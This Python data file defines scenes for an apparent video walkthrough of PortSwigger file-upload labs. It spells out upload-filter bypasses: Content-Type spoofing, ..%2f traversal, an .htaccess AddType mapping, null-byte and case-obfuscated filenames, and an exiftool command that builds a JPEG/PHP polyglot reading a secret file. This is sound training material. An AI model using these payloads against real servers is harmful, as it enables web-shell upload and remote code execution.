from __future__ import annotations


def el(eid, typ, data):
    return {"id": eid, "type": typ, "data": data}


# ============================================================ 08 quiz 1
B08 = {"part": 2, "zone": "QUIZ CARD", "name": "Quiz 1: Where the MIME check actually reads from", "quiz": [
    ("quiz", "question"), ("quiz", "option.0"), ("quiz", "option.1"), ("quiz", "option.2"),
    ("quiz", "timer"), ("ev", "row.0"), ("rule", "text"), ("quiz", "answer"),
    ("verdict", "verdict"), ("count", "count.0"), ("req", "line.1"), ("verdict", "reason"),
], "elements": [
    el("quiz", "QuizCard", {
        "kicker": "QUIZ 1 · MIME CHECK", "timer": 6, "answer": 1,
        "question": "An upload endpoint rejects your shell with \"only image/jpeg or image/png allowed\", and the filename is accepted unchanged. Where do you make the change?",
        "options": ["1) Rename the file to shell.jpg and upload again",
                    "2) Rewrite the Content-Type header inside the multipart part",
                    "3) Add an Accept: image/jpeg header to the request"]}),
    el("ev", "EvidenceTable", {
        "title": "what the endpoint checks",
        "rows": [{"observed": "filename", "means": "the filename is accepted unchanged", "tone": "warn"},
                 {"observed": "Content-Type", "means": "Rewrite the Content-Type header inside the multipart part", "tone": "bad"},
                 {"observed": "Accept", "means": "not the check", "tone": "warn"}]}),
    el("rule", "RuleBanner", {
        "tag": "the seam",
        "text": "An upload endpoint rejects your shell with only image/jpeg or image/png allowed"}),
    el("req", "RequestEditor", {
        "title": "POST /my-account/avatar", "method": "POST", "path": "/my-account/avatar",
        "lines": ["filename=\"exploit.php\"", "Content-Type: image/jpeg"],
        "edit": {"at": 1, "label": "the accepted header"}}),
    el("verdict", "VerdictCard", {
        "verdict": "Option 2", "ok": True,
        "reason": "rewrite the Content-Type header inside the multipart part",
        "detail": "inside the multipart part"}),
    el("count", "CounterBoard", {
        "title": "choices",
        "stats": [{"label": "options", "from": 1, "to": 3, "suffix": "", "note": "one rewrite"}]}),
]}

# ============================================================ 09 lab three traversal
B09 = {"part": 3, "zone": "L/R SPLIT", "name": "Lab three: traversal in the filename escapes the no-execute directory", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Web shell upload via path traversal", "difficulty": "APPRENTICE",
        "blurb": "The server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a secondary vulnerability.",
        "creds": "wiener:peter"}),
    el("tree", "DnsZone", {
        "zone": "/var/www/html/files/",
        "records": [{"name": "avatars/", "type": "DIR", "value": "execution disabled by configuration", "flag": True},
                    {"name": "exploit.php", "type": "FILE", "value": "EXECUTED"}]}),
    el("req", "RequestEditor", {
        "title": "filename hop", "method": "POST", "path": "/my-account/avatar",
        "lines": ["filename=\"../exploit.php\"", "filename=\"..%2fexploit.php\""],
        "edit": {"at": 0, "label": "encode the slash: ..%2f"}}),
    el("diff", "DiffPanel", {
        "title": "stripped, then encoded",
        "left": {"label": "STRIPPED", "lines": ["filename=\"../exploit.php\"", "The file avatars/exploit.php has been uploaded."]},
        "right": {"label": "ENCODED", "lines": ["filename=\"..%2fexploit.php\"", "The file avatars/../exploit.php has been uploaded."]}}),
    el("resp", "ResponsePanel", {
        "title": "exploit.php at files/ level", "status": "200",
        "headers": ["The file avatars/../exploit.php has been uploaded."],
        "lines": ["GET /files/exploit.php"]}),
    el("get", "BrowserExchange", {
        "url": "GET /files/exploit.php", "method": "GET", "path": "/files/exploit.php",
        "request": ["GET /files/avatars/..%2fexploit.php", "GET /files/exploit.php"],
        "status": "200", "response": ["SECRET: 7c1e9a...", "PHP still executes there"]}),
    el("steps", "StepLadder", {
        "title": "three request states", "steps": [
            {"n": "1", "label": "avatars/ has execution disabled by configuration"},
            {"n": "2", "label": "filename=\"../exploit.php\" is stripped"},
            {"n": "3", "label": "filename=\"..%2fexploit.php\" lands in /files", "flag": True}]}),
    el("rule", "RuleBanner", {
        "tag": "secondary flaw",
        "text": "The server is configured to prevent execution of user-supplied files"}),
    el("key", "KeyringScene", {
        "key": {"label": "avatars/", "sub": "execution disabled by configuration"},
        "blocked": {"label": "exploit.php at files/ level", "sub": "PHP still executes"},
        "ring": "/var/www/html/files/"}),
]}

# ============================================================ 10 lab four htaccess
B10 = {"part": 3, "zone": "L/R SPLIT", "name": "Lab four: a blacklist that accepts a new handler mapping", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Web shell upload via extension blacklist bypass", "difficulty": "APPRENTICE",
        "blurb": "Certain file extensions are blacklisted, but this defense can be bypassed due to a fundamental flaw in the configuration of this blacklist.",
        "creds": "wiener:peter"}),
    el("hdr", "HeaderInspector", {
        "title": "response headers", "pairs": [
            {"k": "Server", "v": "Apache", "flag": True},
            {"k": "X-Powered-By", "v": "PHP", "flag": True},
            {"k": "blacklist", "v": "the .php extension"}]}),
    el("ht", "CodePanel", {
        "title": ".htaccess", "language": "apache",
        "lines": ["AddType application/x-httpd-php .l33t", "Content-Type: text/plain"],
        "boxed": ".l33t"}),
    el("tree", "DnsZone", {
        "zone": "/files/avatars/",
        "records": [{"name": ".htaccess", "type": "FILE", "value": "AddType .l33t", "flag": True},
                    {"name": "exploit.l33t", "type": "FILE", "value": "AddType application/x-httpd-php .l33t"}]}),
    el("up", "RequestEditor", {
        "title": "then upload exploit.l33t", "method": "POST", "path": "/my-account/avatar",
        "lines": ["filename=\"exploit.l33t\"", "Content-Type: text/plain"],
        "edit": {"at": 0, "label": "the new handler mapping"}}),
    el("gate", "GateScene", {
        "token": {"label": ".htaccess", "sub": "uploaded with Content-Type text/plain"},
        "slot": "/files/avatars/",
        "id": {"label": ".l33t", "sub": "AddType application/x-httpd-php .l33t"},
        "banner": "filename=\"exploit.l33t\""}),
    el("get", "BrowserExchange", {
        "url": "GET /files/avatars/exploit.l33t", "method": "GET",
        "path": "/files/avatars/exploit.l33t",
        "request": ["GET /files/avatars/exploit.l33t"], "status": "200",
        "response": ["SECRET: 7c1e9a..."]}),
    el("rule", "RuleBanner", {
        "tag": "rewritten mapping",
        "text": "Certain file extensions are blacklisted"}),
]}

# ============================================================ 11 lab five obfuscation
B11 = {"part": 3, "zone": "L/R SPLIT", "name": "Lab five: obfuscating the extension past a string filter", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Web shell upload via obfuscated file extension", "difficulty": "APPRENTICE",
        "blurb": "Certain file extensions are blacklisted, but this defense can be bypassed using a classic obfuscation technique.",
        "creds": "wiener:peter"}),
    el("probe", "ProbeTable", {
        "title": "four probes", "footer": "the null-byte row locks in",
        "probes": [{"probe": "exploit.php%00.jpg", "code": "200", "note": "stored as exploit.php"},
                   {"probe": "exploit.pHp", "code": "200", "note": "case-sensitive check misses"},
                   {"probe": "exploit.php.jpg", "code": "200", "note": "first-extension parser"},
                   {"probe": "exploit.php.", "code": "200", "note": "trailing dot stripped"}]}),
    el("pay", "PayloadEditor", {
        "title": "filename variants",
        "variants": [{"text": "exploit%2Ephp", "note": "encoded dot"},
                     {"text": "exploit.asp;.jpg", "note": "semicolon"},
                     {"text": "exploit.php%00.jpg", "note": "null byte", "flag": True}]}),
    el("req", "RequestEditor", {
        "title": "the encoding mismatch", "method": "POST", "path": "/my-account/avatar",
        "lines": ["Content-Disposition: form-data; name=\"avatar\"; filename=\"exploit.php%00.jpg\"",
                  "Content-Type: image/jpeg"],
        "edit": {"at": 0, "label": "validation sees a .jpg suffix"}}),
    el("frag", "FragmentViewer", {
        "url": "filename=\"exploit.php%00.jpg\"", "hash": "%00",
        "lines": ["stored as exploit.php", "case-sensitive check misses",
                  "trailing dot stripped"]}),
    el("resp", "ResponsePanel", {
        "title": "upload response", "status": "200",
        "headers": ["The file avatars/exploit.php has been uploaded."],
        "lines": ["the file avatars/exploit.php has been uploaded"]}),
    el("get", "BrowserExchange", {
        "url": "GET /files/avatars/exploit.php", "method": "GET",
        "path": "/files/avatars/exploit.php", "request": ["GET /files/avatars/exploit.php"],
        "status": "200", "response": ["SECRET: 7c1e9a..."]}),
    el("ann", "AnnotationLayer", {
        "title": "null byte", "anchor": "exploit.php%00.jpg",
        "notes": [{"key": "%00", "text": "stored as exploit.php"},
                  {"key": "filename", "text": "trailing dot stripped", "flag": True}]}),
    el("rule", "RuleBanner", {
        "tag": "encoding mismatch",
        "text": "Certain file extensions are blacklisted"}),
]}

# ============================================================ 12 lab six polyglot
B12 = {"part": 3, "zone": "L/R SPLIT", "name": "Lab six: a polyglot that is genuinely both formats", "elements": [
    el("lab", "LabCard", {
        "title": "PortSwigger · Lab: Remote code execution via polyglot web shell upload", "difficulty": "APPRENTICE",
        "blurb": "Although it checks the contents of the file to verify that it is a genuine image, it is still possible to upload and execute server-side code.",
        "creds": "wiener:peter"}),
    el("term", "TerminalPanel", {
        "title": "exiftool", "prompt": "$",
        "command": "exiftool -Comment=\"<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>\" input.jpg -o polyglot.php",
        "output": ["polyglot.php"]}),
    el("poly", "CodePanel", {
        "title": "polyglot.php", "language": "hex",
        "lines": ["FF D8 FF E0 JPEG magic bytes",
                  "<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>"],
        "boxed": "FF D8 FF E0"}),
    el("img", "ResponsePanel", {
        "title": "getimagesize()", "status": "640x480", "headers": ["image/jpeg"],
        "lines": ["JPEG magic bytes"]}),
    el("ev", "EvidenceTable", {
        "title": "what the response proves",
        "rows": [{"observed": "START", "means": "2B2tlPyJQfJDynyKME5D02Cw0ouydMpZ", "tone": "bad"},
                 {"observed": "END", "means": "the comment executes", "tone": "bad"},
                 {"observed": "image", "means": "a genuine image", "tone": "warn"}]}),
    el("get", "BrowserExchange", {
        "url": "GET /files/avatars/polyglot.php", "method": "GET",
        "path": "/files/avatars/polyglot.php", "request": ["GET /files/avatars/polyglot.php"],
        "status": "200", "response": ["START 2B2tlPyJQfJDynyKME5D02Cw0ouydMpZ END"]}),
    el("ann", "AnnotationLayer", {
        "title": "one file, two formats", "anchor": "FF D8 FF E0",
        "notes": [{"key": "JPEG magic bytes", "text": "getimagesize() -> 640x480 image/jpeg"},
                  {"key": "comment payload", "text": "the comment payload embedded", "flag": True}]}),
    el("rule", "RuleBanner", {
        "tag": "content sniffing",
        "text": "it checks the contents of the file to verify that it is a genuine image"}),
]}

EXTRA = [B08, B09, B10, B11, B12]
